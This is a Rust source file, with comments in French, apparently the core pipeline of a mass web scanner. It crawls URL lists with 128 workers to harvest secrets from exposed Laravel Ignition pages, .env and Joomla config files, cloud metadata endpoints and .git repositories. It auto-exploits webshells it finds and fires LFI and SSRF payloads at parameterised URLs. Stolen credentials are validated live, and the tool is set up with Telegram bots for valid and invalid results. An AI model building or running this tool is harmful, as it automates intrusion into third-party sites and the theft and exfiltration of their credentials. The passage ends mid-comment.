//! Pipeline producer/workers : 4 étages par URL, fan-out borné, sortie anticipée.

use crate::concurrency::ConcurrencyControl;
use crate::config::*;
use crate::crawler_js::JsCrawler;
use crate::dedup::hash_url;
use crate::errors::FetchError;
use crate::fetch::{is_transport, FetchResponse, FingerprintPool};
use crate::gitdump::GitDumper;
use crate::journal::JournalWriter;
use crate::normalize::{normalize_url, registrable_domain};
use crate::paths::PATHS;
use crate::probe;
use crate::report::Reporter;
use crate::score::determine_severity;
use crate::secrets::extract_secrets;
use crate::state::State;
use crate::logger::Logger;
use crate::telegram_send::TelegramWorker;
use crate::types::Finding;
use crate::types::Secret;
use crate::validate_live;
use crate::waf;
use dashmap::DashSet;
use std::fs::File;
use std::io::{BufRead, BufReader};
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};
use tokio::task::JoinSet;

const NUM_WORKERS: usize = 128;        // 128 workers comme grah

/// Nombre d'URLs sondées au démarrage (bissection réseau).
const PROBE_SAMPLES: u64 = 30;
static PROBED: AtomicU64 = AtomicU64::new(0);

pub struct Pipeline {
    pub state: Arc<State>,
    journal: JournalWriter,
    reporter: Reporter,
    fingerprint_pool: FingerprintPool,
    concurrency: ConcurrencyControl,
    telegram_worker: Option<TelegramWorker>,
    telegram_handle: Option<thread::JoinHandle<()>>,
    cancel_token: tokio_util::sync::CancellationToken,
    hosts_paths_done: Arc<DashSet<String>>,
    hosts_probed_done: Arc<DashSet<String>>,
    hosts_git_done: Arc<DashSet<String>>,
    hosts_joomla_done: Arc<DashSet<String>>,
    hosts_metadata_done: Arc<DashSet<String>>,
    js_pages_per_domain: Arc<dashmap::DashMap<String, AtomicU64>>,
    logger: Arc<Logger>,
    validation_tx: async_channel::Sender<Finding>,
    checker_state: Arc<validate_live::CheckerState>,
}

impl Pipeline {
    pub fn new(
        run_dir: PathBuf,
        cancel_token: tokio_util::sync::CancellationToken,
        telegram_config: Option<(String, String, String, String)>,
        logger: Arc<Logger>,
    ) -> anyhow::Result<Self> {
        let state = Arc::new(State::new(&run_dir));

        let journal_path = run_dir.join("events.jsonl");
        let journal = JournalWriter::spawn(journal_path)?;

        let findings_path = run_dir.join("findings.jsonl");
        let summary_path = run_dir.join("summary.json");
        let reporter = Reporter::spawn(findings_path, summary_path)?;

        let fingerprint_pool = FingerprintPool::new()?;
        let concurrency = ConcurrencyControl::new();

        let (telegram_worker, telegram_handle, telegram_config_for_checker) = if let Some((valid_token, valid_chat_id, invalid_token, invalid_chat_id)) = telegram_config {
            let (worker, handle_valid, _handle_invalid) = TelegramWorker::spawn(
                valid_token.clone(),
                valid_chat_id.clone(),
                invalid_token.clone(),
                invalid_chat_id.clone(),
            );
            // On ne garde qu'un handle pour simplifier, les 2 seront join plus tard
            (Some(worker), Some(handle_valid), Some((valid_token, valid_chat_id, invalid_token, invalid_chat_id)))
        } else {
            (None, None, None)
        };

        // Créer le CheckerState avec la config complète (2 bots) pour validate_live
        let checker_state = validate_live::CheckerState::new(telegram_config_for_checker);

        // Canal de validation temporaire, sera remplacé dans run()
        let (validation_tx, _validation_rx) = async_channel::bounded(1);

        Ok(Self {
            state,
            journal,
            reporter,
            fingerprint_pool,
            concurrency,
            telegram_worker,
            telegram_handle,
            cancel_token,
            hosts_paths_done: Arc::new(DashSet::new()),
            hosts_probed_done: Arc::new(DashSet::new()),
            hosts_git_done: Arc::new(DashSet::new()),
            hosts_joomla_done: Arc::new(DashSet::new()),
            hosts_metadata_done: Arc::new(DashSet::new()),
            js_pages_per_domain: Arc::new(dashmap::DashMap::new()),
            logger,
            validation_tx,
            checker_state,
        })
    }

    pub fn concurrency(&self) -> &ConcurrencyControl {
        &self.concurrency
    }

    /// Lance le pipeline complet : producer + workers.
    pub async fn run(mut self, input_file: PathBuf) -> anyhow::Result<()> {
        let _start = Instant::now();

        // UNBOUNDED pour que le producer ne bloque JAMAIS
        let (tx, rx) = async_channel::unbounded::<(String, u8)>();
        // Ne PAS cloner tx - utiliser Arc pour partager la même référence
        let tx_crawl = Arc::new(tx);

        // === VALIDATION WORKERS ===
        let (tx_validate, rx_validate) = async_channel::bounded::<Finding>(CHANNEL_CAP_VALIDATE);
        self.validation_tx = tx_validate.clone();

        let producer_handle = {
            let cancel = self.cancel_token.clone();
            let tx_producer = Arc::clone(&tx_crawl);
            thread::spawn(move || {
                producer_loop(input_file, tx_producer, cancel);
            })
        };

        let mut workers = JoinSet::new();

        // Spawner les workers de validation
        let validation_worker_count = crate::adapt::validate_workers();
        // Debug: workers validation = {validation_worker_count}
        for _ in 0..validation_worker_count {
            let rx = rx_validate.clone();
            let reporter = self.reporter.clone();
            let journal = self.journal.clone();
            let telegram = self.telegram_worker.clone();
            let cancel = self.cancel_token.clone();
            
            workers.spawn(async move {
                validation_worker_loop(rx, reporter, journal, telegram, cancel).await;
            });
        }

        for _ in 0..NUM_WORKERS {
            let rx_clone = rx.clone();
            let state = Arc::clone(&self.state);
            let journal = self.journal.clone();
            let reporter = self.reporter.clone();
            let pool = self.fingerprint_pool.clone();
            let concurrency = self.concurrency.clone();
            let telegram = self.telegram_worker.clone();
            let cancel = self.cancel_token.clone();
            let hosts_paths_done = Arc::clone(&self.hosts_paths_done);
            let hosts_probed_done = Arc::clone(&self.hosts_probed_done);
            let hosts_git_done = Arc::clone(&self.hosts_git_done);
            let hosts_joomla_done = Arc::clone(&self.hosts_joomla_done);
            let hosts_metadata_done = Arc::clone(&self.hosts_metadata_done);
            let js_pages = Arc::clone(&self.js_pages_per_domain);
            // Partager la même référence Arc au lieu de cloner le sender
            let tx_crawl_worker = Arc::clone(&tx_crawl);
            let logger = Arc::clone(&self.logger);
            let validation_tx = tx_validate.clone();
            let checker_state = Arc::clone(&self.checker_state);

            workers.spawn(async move {
                worker_loop(
                    rx_clone,
                    state,
                    journal,
                    reporter,
                    pool,
                    concurrency,
                    telegram,
                    cancel,
                    hosts_paths_done,
                    hosts_probed_done,
                    hosts_git_done,
                    hosts_joomla_done,
                    hosts_metadata_done,
                    js_pages,
                    tx_crawl_worker,
                    logger,
                    validation_tx,
                    checker_state,
                )
                .await;
            });
        }

        let _ = tokio::task::spawn_blocking(move || producer_handle.join()).await;

        // Producer fini = toutes URLs envoyées dans le canal
        // Maintenant drop TOUTES les références au sender pour fermer le canal
        drop(tx_crawl);  // Drop notre référence Arc
        drop(tx_validate);

        while workers.join_next().await.is_some() {}

        // Désactiver l'ancien système de summary Telegram - validate_live gère ses propres messages
        // if let Some(tg) = &self.telegram_worker {
        //     let verified = self.state.get_verified();
        //     let timeout = self.state.get_timeout();
        //     let failed = self.state.get_failed();
        //     let vulnerable = self.state.get_vulnerable();
        //     let credentials = self.state.get_credentials();
        //     let elapsed = format!("{}s", start.elapsed().as_secs());
        //     tg.send_summary(verified + timeout + failed, vulnerable, credentials, elapsed);
        //     tg.send_shutdown();
        // }

        if let Some(handle) = self.telegram_handle {
            let _ = handle.join();
        }

        Ok(())
    }
}

/// Producer : lit le fichier ligne par ligne, profondeur 0.
fn producer_loop(
    path: PathBuf,
    tx: Arc<async_channel::Sender<(String, u8)>>,
    cancel: tokio_util::sync::CancellationToken,
) {
    let file = match File::open(&path) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("Failed to open input file: {e}");
            return;
        }
    };

    let reader = BufReader::new(file);

    for line in reader.lines() {
        if cancel.is_cancelled() {
            break;
        }

        let Ok(url) = line else { continue };
        let trimmed = url.trim();

        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }

        if tx.send_blocking((trimmed.to_string(), 0)).is_err() {
            break;
        }
    }
}

/// Worker de validation : consomme le canal de findings à valider.
async fn validation_worker_loop(
    rx: async_channel::Receiver<Finding>,
    reporter: Reporter,
    journal: JournalWriter,
    _telegram: Option<TelegramWorker>,
    cancel: tokio_util::sync::CancellationToken,
) {
    loop {
        let finding = match rx.recv().await {
            Ok(f) => f,
            Err(_) => break,
        };

        if cancel.is_cancelled() {
            break;
        }

        // Valider avec timeout
        let result = tokio::time::timeout(
            Duration::from_secs(VALIDATE_TIMEOUT_S),
            crate::validate::validate_finding(&finding)
        ).await;

        let validation_result = match result {
            Ok(Some(r)) => r,
            Ok(None) => {
                // Validation inconclusive (timeout réseau, erreur)
                // Malgré tout, envoyer vers Telegram en tant qu'invalide
                journal.log(crate::journal::JournalEvent::FindingValidated {
                    url: finding.url.clone(),
                    family: finding.secret.family.clone(),
                    valid: false,
                    details: "Validation inconclusive".to_string(),
                });
                
                // Créer un ValidationResult par défaut
                crate::types::ValidationResult {
                    valid: false,
                    details: "Validation inconclusive".to_string(),
                    metadata: serde_json::Value::Null,
                }
            }
            Err(_) => {
                // Timeout global
                journal.log(crate::journal::JournalEvent::FindingValidated {
                    url: finding.url.clone(),
                    family: finding.secret.family.clone(),
                    valid: false,
                    details: "Validation timeout".to_string(),
                });
                
                // Créer un ValidationResult par défaut
                crate::types::ValidationResult {
                    valid: false,
                    details: "Validation timeout".to_string(),
                    metadata: serde_json::Value::Null,
                }
            }
        };

        // Journaliser
        journal.log(crate::journal::JournalEvent::FindingValidated {
            url: finding.url.clone(),
            family: finding.secret.family.clone(),
            valid: validation_result.valid,
            details: validation_result.details.clone(),
        });

        // Mettre à jour le finding avec validation
        let mut validated_finding = finding.clone();
        validated_finding.validation = Some(validation_result.clone());

        // Reporter dans findings.jsonl
        reporter.report_finding(validated_finding.clone());

        // NE PLUS envoyer à Telegram ici - validate_live.rs gère déjà l'envoi avec le bon format
        // L'ancien worker Telegram est désactivé pour éviter les doublons
    }
}

/// Worker : reçoit (URL, depth) et applique les 4 étages.
#[allow(clippy::too_many_arguments)]
async fn worker_loop(
    rx: async_channel::Receiver<(String, u8)>,
    state: Arc<State>,
    journal: JournalWriter,
    reporter: Reporter,
    pool: FingerprintPool,
    concurrency: ConcurrencyControl,
    telegram: Option<TelegramWorker>,
    cancel: tokio_util::sync::CancellationToken,
    hosts_paths_done: Arc<DashSet<String>>,
    hosts_probed_done: Arc<DashSet<String>>,
    hosts_git_done: Arc<DashSet<String>>,
    hosts_joomla_done: Arc<DashSet<String>>,
    hosts_metadata_done: Arc<DashSet<String>>,
    js_pages: Arc<dashmap::DashMap<String, AtomicU64>>,
    tx_crawl: Arc<async_channel::Sender<(String, u8)>>,
    logger: Arc<Logger>,
    validation_tx: async_channel::Sender<Finding>,
    checker_state: Arc<validate_live::CheckerState>,
) {
    loop {
        // Utiliser timeout court pour éviter que les workers s'endorment
        // Si pas de travail pendant 100ms, retry immédiatement
        let result = tokio::time::timeout(
            Duration::from_millis(100),
            rx.recv()
        ).await;
        
        let (url, depth) = match result {
            Ok(Ok(item)) => item,
            Ok(Err(_)) => break, // Channel fermé
            Err(_) => continue,  // Timeout - retry immédiatement pour garder le worker actif
        };

        if cancel.is_cancelled() {
            break;
        }

        if depth > CRAWLER_MAX_DEPTH {
            continue;
        }

        let normalized = match normalize_url(&url) {
            Ok(n) => n,
            Err(e) => {
                logger.error(format!("Normalization failed for {url}: {e:?}"));
                state.inc_failed();
                continue;
            }
        };

        let parsed_url = match url::Url::parse(&normalized) {
            Ok(u) => u,
            Err(e) => {
                logger.error(format!("URL parsing failed: {e:?}"));
                state.inc_failed();
                continue;
            }
        };

        let hash = hash_url(
            parsed_url.host_str().unwrap_or(""),
            parsed_url.path(),
            parsed_url.query().unwrap_or(""),
        );
        if !state.insert_url(hash) {
            continue;
        }

        let (host, scheme, port) = match extract_host_and_scheme(&normalized) {
            Ok(h) => h,
            Err(e) => {
                logger.error(format!("Host extraction failed for {normalized}: {e:?}"));
                state.inc_failed();
                continue;
            }
        };

        let domain = registrable_domain(&host);

        let base = match port {
            Some(p) => format!("{scheme}://{host}:{p}"),
            None => format!("{scheme}://{host}"),
        };

        journal.log(crate::journal::JournalEvent::UrlSeen {
            url: normalized.clone(),
            host: host.clone(),
            depth,
        });

        // Incrémenter le compteur dès qu'on commence à traiter l'URL
        state.inc_url_processed();
        
        // Log de debug périodique
        let urls_proc = state.get_urls_processed();
        if urls_proc % 50 == 0 {
            logger.info(format!("[PROGRESS] {} URLs démarrées", urls_proc));
        }

        // Bissection réseau sur les premières URLs seulement.
        if depth == 0 && PROBED.fetch_add(1, Ordering::Relaxed) < PROBE_SAMPLES {
            crate::netprobe::probe_url(&pool, &journal, &normalized).await;
        }

        let url_result = tokio::time::timeout(
            Duration::from_secs(URL_DEADLINE),
            process_url_with_concurrency(
                &normalized,
                &host,
                &domain,
                &base,
                depth,
                &pool,
                &concurrency,
                &reporter,
                &telegram,
                &state,
                &cancel,
                &hosts_paths_done,
                &hosts_probed_done,
                &hosts_git_done,
                &hosts_joomla_done,
                &hosts_metadata_done,
                &js_pages,
                &tx_crawl,
                &validation_tx,
                &checker_state,
            ),
        )
        .await;

        match url_result {
            Ok(Ok(())) => {
                logger.info(format!("✓ URL processed successfully: {normalized}"));
                state.inc_verified_for_host(&host);
            }
            Ok(Err(())) => {
                logger.warn(format!("✗ URL processing failed: {normalized}"));
                state.inc_failed_for_host(&host);
            }
            Err(_) => {
                logger.warn(format!("⏱ URL timeout: {normalized}"));
                state.inc_timeout_for_host(&host);
            }
        }
    }
}

#[allow(clippy::too_many_arguments)]
async fn process_url_with_concurrency(
    normalized: &str,
    host: &str,
    domain: &str,
    base: &str,
    depth: u8,
    pool: &FingerprintPool,
    concurrency: &ConcurrencyControl,
    reporter: &Reporter,
    telegram: &Option<TelegramWorker>,
    state: &Arc<State>,
    cancel: &tokio_util::sync::CancellationToken,
    hosts_paths_done: &Arc<DashSet<String>>,
    hosts_probed_done: &Arc<DashSet<String>>,
    hosts_git_done: &Arc<DashSet<String>>,
    hosts_joomla_done: &Arc<DashSet<String>>,
    hosts_metadata_done: &Arc<DashSet<String>>,
    js_pages: &Arc<dashmap::DashMap<String, AtomicU64>>,
    tx_crawl: &async_channel::Sender<(String, u8)>,
    validation_tx: &async_channel::Sender<Finding>,
    checker_state: &Arc<validate_live::CheckerState>,
) -> Result<(), ()> {
    if cancel.is_cancelled() {
        return Err(());
    }

    let mut fail_streak: u32 = 0;

    // === ÉTAGE 0 : IGNITION (Laravel debug) - Test rapide AVANT tout ===
    // Si Ignition est exposé, on obtient TOUT le .env en une requête → jackpot instantané
    // Teste en premier pour éviter de perdre du temps sur paths si déjà gagné
    // NOTE: Ignition est maintenant AUSSI dans paths.rs pour être testé sur chaque domain
    match crate::ignition::test_ignition(pool, base).await {
        Ok(findings) if !findings.is_empty() => {
            for (ignition_url, body) in findings {
                // Extrait le contenu .env du JSON/HTML Ignition
                if let Some(env_content) = crate::ignition::extract_env_from_ignition(&body) {
                    let _found_creds = process_secrets(
                        &env_content,
                        &ignition_url,
                        host,
                        200, // Ignition success = 200
                        env_content.len() as u64,
                        reporter,
                        telegram,
                        state,
                        validation_tx,
                        checker_state,
                    );
                    // Ne PLUS arrêter - continuer vers paths, K8S, crawl, LFI/SSRF, gitdump
                }
            }
        }
        _ => {
            // Pas d'Ignition trouvé - continuer le scan normal
        }
    }

    // === ÉTAGE 1 : PATHS en fan-out borné, une seule fois par HOST ===
    // Indexer par host au lieu de base pour éviter duplication http/https
    if hosts_paths_done.insert(host.to_string()) {
        let baseline = fetch_baseline(base, pool, concurrency, host).await;

        let mut set: JoinSet<(String, Result<FetchResponse, FetchError>)> = JoinSet::new();
        let mut idx = 0usize;

        loop {
            while set.len() < PATHS_FANOUT && idx < PATHS.len() {
                if cancel.is_cancelled() || fail_streak >= 20 {
                    break;
                }

                let Some(path) = PATHS.get(idx) else { break };
                idx += 1;
                let full_url = build_path_url(base, path);

                let pool_c = pool.clone();
                let conc_c = concurrency.clone();
                let host_c = host.to_string();

                set.spawn(async move {
                    let r = fetch_limited(&pool_c, &conc_c, &host_c, &full_url).await;
                    (full_url, r)
                });
            }

            if set.is_empty() {
                break;
            }

            // TIMEOUT sur join_next pour ne pas bloquer indéfiniment
            let joined = tokio::time::timeout(
                Duration::from_secs(10),
                set.join_next()
            ).await;
            
            let Some(Ok((full_url, result))) = joined.ok().flatten() else { 
                // Timeout ou erreur - abort et continue
                if set.is_empty() {
                    break;
                }
                continue; 
            };

            match result {
                Ok(resp) => {
                    let soft_404 = resp.is_success()
                        && baseline
                            .as_ref()
                            .is_some_and(|(len, title)| is_soft_404(&resp, *len, title));

                    // Incrémenter fail_streak sur 4xx/5xx (sauf 403/429) OU sur un 200
                    // soft-404 : dans les deux cas ce n'est pas un résultat exploitable,
                    // et un domaine qui répond 200 soft-404 partout doit pouvoir sortir
                    // tôt comme un domaine qui répond 404 partout (§6-B point 2).
                    if soft_404 || (resp.status >= 400 && resp.status != 403 && resp.status != 429) {
                        fail_streak += 1;
                    } else {
                        fail_streak = 0;
                    }

                    if resp.is_success() && !soft_404 {
                        let path = full_url.strip_prefix(base).unwrap_or(&full_url);
                        
                        // Détection webshell (sur texte)
                        let text = resp.text().unwrap_or_default();
                        if let Some(family) = crate::shells::detect(path, &text) {
                            emit_finding(
                                family,
                                "path",
                                path,
                                "",
                                &full_url,
                                host,
                                resp.status,
                                resp.body.len() as u64,
                                0.0,
                                None,
                                reporter,
                                state,
                                validation_tx,
                            );
                            
                            // ✅ EXPLOITATION AUTOMATIQUE DU WEBSHELL
                            if family == "WEBSHELL" {
                                let webshell_secrets = crate::webshell_exploit::exploit_webshell(
                                    &full_url,
                                    pool,
                                ).await;
                                
                                for secret in webshell_secrets {
                                    emit_finding(
                                        &secret.family,
                                        &secret.field,
                                        &secret.value,
                                        &secret.context,
                                        &secret.url,
                                        host,
                                        resp.status,
                                        secret.value.len() as u64,
                                        secret.entropy,
                                        secret.mail_from.clone(),
                                        reporter,
                                        state,
                                        validation_tx,
                                    );
                                }
                            }
                        }
                        
                        // Détection backup (sur binaire)
                        if let Some(family) = crate::backups::detect(path, &resp.body) {
                            emit_finding(
                                family,
                                "path",
                                path,
                                "",
                                &full_url,
                                host,
                                resp.status,
                                resp.body.len() as u64,
                                0.0,
                                None,
                                reporter,
                                state,
                                validation_tx,
                            );
                        }
                        
                        process_secrets(
                            &text,
                            &full_url,
                            host,
                            resp.status,
                            resp.body.len() as u64,
                            reporter,
                            telegram,
                            state,
                            validation_tx,
                            checker_state,
                        );
                        // Ne PLUS arrêter au premier secret - continuer le scan
                    }
                }
                Err(e) if is_transport(&e) => {
                    fail_streak += 1;
                }
                Err(_) => {}
            }
        }

        set.abort_all();
    }

    // === ÉTAGE 1.6 : JOOMLA configuration.php exposé (une fois par HOST) ===
    if hosts_joomla_done.insert(host.to_string()) {
        if let Ok(findings) = crate::joomla::test_joomla(pool, concurrency, base, host).await {
            for (joomla_url, body) in findings {
                // Extraire credentials plutôt qu'émettre le fichier entier
                if let Some((db_host, db_user, db_pass, db_name)) = crate::joomla::extract_joomla_credentials(&body) {
                    let value = format!("{}:{}:{}:{}", db_host, db_user, db_pass, db_name);
                    let context = format!("Joomla DB config from {}", db_name);
                    
                    emit_finding(
                        "JOOMLA_CONFIG",
                        "db_credentials",
                        &value,
                        &context,
                        &joomla_url,
                        host,
                        200,
                        body.len() as u64,
                        0.0,
                        None,
                        reporter,
                        state,
                        validation_tx,
                    );
                }
                
                // Scanner le corps pour d'autres secrets ($secret, $ftp_pass, etc.)
                process_secrets(
                    &body,
                    &joomla_url,
                    host,
                    200,
                    body.len() as u64,
                    reporter,
                    telegram,
                    state,
                    validation_tx,
                    checker_state,
                );
            }
        }
    }

    // Domaine avec 20+ échecs: continuer vers K8S puis gitdump (ne plus sauter LFI/SSRF)
    // fail_streak est réinitialisé à 0 à l'étage 2, donc pas de problème pour K8S

    // === ÉTAGE 2 : K8S PROBES (une fois par HOST) ===
    if hosts_probed_done.insert(host.to_string()) {
        fail_streak = 0;
        
        // === ÉTAGE 2.1 : Test direct métadonnées cloud ===
        if hosts_metadata_done.insert(host.to_string()) {
            // Acquérir permit pour respecter PER_HOST_CONCURRENCY avec timeout rapide
            let _permit = tokio::time::timeout(
                Duration::from_secs(5),
                concurrency.acquire(host)
            ).await;
            
            // Si timeout, on continue quand même sans permit plutôt que bloquer
            if let Ok(findings) = crate::ssrf::test_direct_metadata(pool, host).await {
                for (url, body) in findings {
                    emit_finding(
                        "CLOUD_METADATA",
                        "metadata",
                        &body,
                        "",
                        &url,
                        host,
                        200,
                        body.len() as u64,
                        0.0,
                        None,
                        reporter,
                        state,
                        validation_tx,
                    );
                    process_secrets(
                        &body,
                        &url,
                        host,
                        200,
                        body.len() as u64,
                        reporter,
                        telegram,
                        state,
                        validation_tx,
                        checker_state,
                    );
                }
            }
        }
        
        let scheme = if base.starts_with("https://") { "https" } else { "http" };

        // Paralléliser comme l'étage 1 plutôt qu'un `for ... .await` séquentiel : les
        // ports K8S exotiques (10250/10255/6443/8001/8443) sont souvent filtrés/DROP,
        // et un connect-timeout de 5 s par port en séquentiel pouvait coûter jusqu'à
        // ~60 s/domaine, épuisant `URL_DEADLINE` (§6-B point 4).
        let mut probe_items = probe::generate_probe_items(host, scheme).into_iter();
        let mut set: JoinSet<(String, Result<FetchResponse, FetchError>)> = JoinSet::new();

        loop {
            while set.len() < PROBE_FANOUT {
                if cancel.is_cancelled() || fail_streak >= 25 {
                    break;
                }
                let Some(item) = probe_items.next() else { break };

                let pool_c = pool.clone();
                let conc_c = concurrency.clone();
                let host_c = host.to_string();
                let url_c = item.url;

                set.spawn(async move {
                    let r = fetch_limited(&pool_c, &conc_c, &host_c, &url_c).await;
                    (url_c, r)
                });
            }

            if set.is_empty() {
                break;
            }

            // TIMEOUT sur join_next pour ne pas bloquer indéfiniment
            let joined = tokio::time::timeout(
                Duration::from_secs(10),
                set.join_next()
            ).await;
            
            let Some(Ok((item_url, result))) = joined.ok().flatten() else { 
                // Timeout ou erreur - abort et continue
                if set.is_empty() {
                    break;
                }
                continue; 
            };

            match result {
                Ok(resp) => {
                    fail_streak = 0;
                    if resp.is_success() {
                        let text = resp.text().unwrap_or_default();
                        let _found_creds = process_secrets(
                            &text,
                            &item_url,
                            host,
                            resp.status,
                            resp.body.len() as u64,
                            reporter,
                            telegram,
                            state,
                            validation_tx,
                            checker_state,
                        );
                        // Ne PLUS arrêter - continuer le scan (étages 3, 3.5, 4)
                    }
                }
                Err(e) if is_transport(&e) => {
                    fail_streak += 1;
                }
                Err(_) => {}
            }
        }

        set.abort_all();
    }

    // === ÉTAGE 3 : CRAWL JS + AJAX ENDPOINTS ===
    match fetch_limited(pool, concurrency, host, normalized).await {
        Ok(resp) if resp.is_success() => {
            let content_type = detect_content_type(&resp, normalized);
            let text = resp.text().unwrap_or_default();

            process_secrets(
                &text,
                normalized,
                host,
                resp.status,
                resp.body.len() as u64,
                reporter,
                telegram,
                state,
                validation_tx,
                checker_state,
            );
            
            // Ne PLUS arrêter au premier secret - continuer vers crawling

            // JS CRAWLER - Extraire URLs JS
            if matches!(content_type, ContentType::Js) {
                let counter = js_pages
                    .entry(domain.to_string())
                    .or_insert_with(|| AtomicU64::new(0));
                if counter.fetch_add(1, Ordering::Relaxed) < CRAWLER_MAX_JS_PER_DOMAIN {
                    if let Ok(urls) = JsCrawler::extract_urls(&text, normalized) {
                        for extracted in urls
                            .iter()
                            .filter(|u| {
                                // Parser l'URL et vérifier l'extension du path (pas la query string)
                                url::Url::parse(u)
                                    .ok()
                                    .and_then(|parsed| {
                                        let path = parsed.path();
                                        Some(path.ends_with(".js") || path.ends_with(".mjs") || path.ends_with(".cjs"))
                                    })
                                    .unwrap_or(false)
                            })
                            .take(15)
                        {
                            if same_host(extracted, host) {
                                let _ = tx_crawl.try_send((extracted.clone(), depth + 1));
                            }
                        }
                    }
                }
            }

            // AJAX ENDPOINTS - Extraire endpoints API/AJAX du JS ou HTML
            if matches!(content_type, ContentType::Js) || matches!(content_type, ContentType::Html) {
                let ajax_endpoints = extract_ajax_endpoints(&text, normalized);
                for endpoint in ajax_endpoints.into_iter().take(10) {
                    if same_host(&endpoint, host) {
                        let _ = tx_crawl.try_send((endpoint, depth + 1));
                    }
                }
            }
        }
        Ok(_) => {
            // Réponse reçue (même si 4xx/5xx) - continuer vers LFI/SSRF puis git dump
        }
        Err(_) => {
            // Erreur transport sur URL principale - continuer vers LFI/SSRF puis git dump
        }
    }

    // === ÉTAGE 3.5 : LFI/SSRF EXPLOITATION (sur TOUTES URLs avec paramètres) ===
    // Budget séparé : LFI 300 payloads/host (~4 URLs), SSRF 60 payloads/host (~4 URLs)
    // LFI: 6 fichiers × 5 profondeurs = 30 payloads par param, max 3 params = 90/URL
    // SSRF: 5 endpoints cloud par param, max 3 params = 15/URL
    // Les deux passent par fetch_limited_with_headers (permit + autoscale + retry + WAF + headers)
    // PARALLÈLE: Lancer LFI et SSRF simultanément pour économiser du temps
    if normalized.contains('?') {
        let lfi_task = crate::lfi::test_lfi(pool, concurrency, normalized, host);
        let ssrf_task = crate::ssrf::test_ssrf(pool, concurrency, normalized, host);
        
        let (lfi_result, ssrf_result) = tokio::join!(lfi_task, ssrf_task);
        
        // Traiter les résultats LFI
        if let Ok(findings) = lfi_result {
            if !findings.is_empty() {
                for (payload_url, body) in findings {
                    let _found_creds = process_secrets(
                        &body,
                        &payload_url,
                        host,
                        200, // LFI success = 200
                        body.len() as u64,
                        reporter,
                        telegram,
                        state,
                        validation_tx,
                        checker_state,
                    );
                    // Ne PLUS arrêter au premier secret - continuer le scan
                }
            }
        }
        
        // Traiter les résultats SSRF
        if let Ok(findings) = ssrf_result {
            if !findings.is_empty() {
                for (payload_url, body) in findings {
                    process_secrets(
                        &body,
                        &payload_url,
                        host,
                        200, // SSRF success = 200
                        body.len() as u64,
                        reporter,
                        telegram,
                        state,
                        validation_tx,
                        checker_state,
                    );
                    // Ne PLUS arrêter au premier secret - continuer le scan
                }
            }
        }
    }

    // === ÉTAGE 4 : GITDUMP (une fois par domaine) ===
    dump_git(base, host, domain, pool, reporter, telegram, state, cancel, hosts_git_done, validation_tx, checker_state).await;

    Ok(())
}

/// Construit l'URL d'un path candidat en garantissant un unique `/` de séparation,
/// que `path` commence par `/` ou non (les entrées de `paths.rs` sont incohérentes à
/// ce sujet, cf. §6-F point 18). Avant ce correctif, `format!("{base}{}", PATHS[idx])`
/// sur une entrée sans `/` initial (`.env`, `wp-config.php`, `credentials`, ...)
/// produisait `https://host.env` → un host inexistant. Tout le BLOC 1 (haute valeur)
/// de `paths.rs` était inopérant (§6-B point 1, CRITIQUE).
fn build_path_url(base: &str, path: &str) -> String {
    let b = base.trim_end_matches('/');
    if path.starts_with('/') {
        format!("{b}{path}")
    } else {
        format!("{b}/{path}")
    }
}

/// Télécharge et scanne un dépôt .git exposé. Une seule fois par domaine.
#[allow(clippy::too_many_arguments)]
async fn dump_git(
    base: &str,
    host: &str,
    _domain: &str,
    pool: &FingerprintPool,
    reporter: &Reporter,
    telegram: &Option<TelegramWorker>,
    state: &Arc<State>,
    cancel: &tokio_util::sync::CancellationToken,
    hosts_git_done: &Arc<DashSet<String>>,
    validation_tx: &async_channel::Sender<Finding>,
    checker_state: &Arc<validate_live::CheckerState>,
) {
    // Une seule fois par HOST (pas domain)
    if !hosts_git_done.insert(host.to_string()) {
        return;
    }

    let started = Instant::now();
    let Ok(mut dumper) = GitDumper::new() else { return };
    let Ok(blobs) = dumper.discover_and_dump(base, pool).await else {
        return;
    };

    for blob in blobs {
        if cancel.is_cancelled() || started.elapsed() > Duration::from_secs(GIT_MAX_DURATION_S) {
            break;
        }

        let full_path = match &blob.commit_sha {
            Some(commit) => {
                let short = commit.get(..7.min(commit.len())).unwrap_or(commit.as_str());
                format!("{base}/{short}/{}", blob.path)
            }
            None => format!("{base}/{}", blob.path),
        };

        let _found_creds = process_secrets(
            &blob.content,
            &full_path,
            host,
            200,
            blob.size,
            reporter,
            telegram,
            state,
            validation_tx,
            checker_state,
        );
        
        // Ne PLUS break - scanner tous les blobs du .git pour secrets historiques
    }
}

async fn fetch_baseline(
    base: &str,
    pool: &FingerprintPool,
    concurrency: &ConcurrencyControl,
    host: &str,
) -> Option<(usize, String)> {
    let hex8 = format!("{:08x}", rand::random::<u32>());
    let url = format!("{base}/zz-{hex8}");

    // Acquisition avec timeout de 5s (rapide)
    let _permit = {
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            match concurrency.try_acquire(host) {
                Some(p) => break p,
                None => {
                    if tokio::time::Instant::now() >= deadline {
                        // Timeout - skip baseline
                        return None;
                    }
                    tokio::task::yield_now().await;
                    tokio::time::sleep(Duration::from_millis(10)).await;
                }
            }
        }
    };
    
    if let Ok(resp) = waf::fetch_with_variants(pool, &url).await {
        let text = resp.text().unwrap_or_default();
        let title = extract_title(&text);
        return Some((text.len(), title));
    }
    None
}

fn is_soft_404(resp: &FetchResponse, baseline_len: usize, baseline_title: &str) -> bool {
    if resp.status != 200 || baseline_len == 0 {
        return false;
    }

    // Exiger un titre baseline non vide pour éviter faux positifs
    if baseline_title.is_empty() {
        return false;
    }

    let len = resp.body.len();
    if (len.abs_diff(baseline_len) as f64) > (baseline_len as f64 * 0.1) {
        return false;
    }

    match std::str::from_utf8(&resp.body) {
        Ok(text) => extract_title(text) == baseline_title,
        Err(_) => false,
    }
}

fn extract_title(html: &str) -> String {
    let Some(start) = html.find("<title>") else {
        return String::new();
    };
    let rest = html.get(start + 7..).unwrap_or_default();
    let Some(end) = rest.find("</title>") else {
        return String::new();
    };
    rest.get(..end).unwrap_or_default().trim().to_string()
}

fn same_host(candidate: &str, host: &str) -> bool {
    url::Url::parse(candidate)
        .ok()
        .and_then(|u| u.host_str().map(|h| h.eq_ignore_ascii_case(host)))
        .unwrap_or(false)
}

/// Fetch sous permit de concurrence, avec une unique nouvelle tentative sur 429.
///
/// Avant ce correctif, le couple sleep+retry sur 429 vivait dans
